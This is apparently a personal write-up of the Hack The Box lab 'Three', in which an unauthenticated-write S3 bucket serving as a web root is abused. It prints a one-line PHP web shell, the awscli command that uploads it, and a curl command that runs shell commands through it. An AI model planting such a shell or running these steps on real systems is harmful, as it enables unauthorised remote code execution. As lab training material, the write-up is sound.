# Three

## Room info
Platform: Hack The Box, Starting Point.
Tier: 1.
Category: Web + Cloud (AWS S3).
Difficulty: Very Easy.

## Summary
This box exposes an S3-compatible storage service that also serves as the web root. The bucket allowed unauthenticated writes, which let me upload a PHP web shell and read the flag.

## Reconnaissance
An nmap scan showed two open ports:
- 22/tcp, SSH
- 80/tcp, HTTP

The website's contact email revealed the domain `thetoppers.htb`, which I added to `/etc/hosts`.

## Enumeration
I ran a vhost scan to look for subdomains:
```
gobuster vhost -u http://thetoppers.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
```
This found `s3.thetoppers.htb`, which I added to `/etc/hosts`. A request to it returned `{"status": "running"}`, which suggested an S3-compatible storage service.

I installed awscli and configured it with fake values, since the service did not need real AWS credentials:
```
aws configure
aws --endpoint=http://s3.thetoppers.htb s3 ls
aws --endpoint=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```
The bucket contained the website's files, including `index.php`, an `images/` folder, and `.htaccess`.

## Exploitation
The bucket allowed unauthenticated writes and was also the web root for the site. I created a small PHP web shell:
```php
<?php system($_GET["cmd"]); ?>
```
I uploaded it directly into the bucket:
```
aws --endpoint=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb
```
Then I ran commands through it over HTTP:
```
curl "http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt"
```
This returned the flag.

## Problems I Ran Into
My first upload attempt failed with "Could not connect to the endpoint URL" because I had not yet added `s3.thetoppers.htb` to `/etc/hosts`.

## Privilege Escalation
Not needed.

## What I Learned
A misconfigured S3 bucket with public write access that also serves as a website's root directory can lead directly to remote code execution. It is important to add every subdomain discovered during enumeration to `/etc/hosts`, since missing one can block tools from connecting at all.

## Flag
Found and submitted on HTB platform.
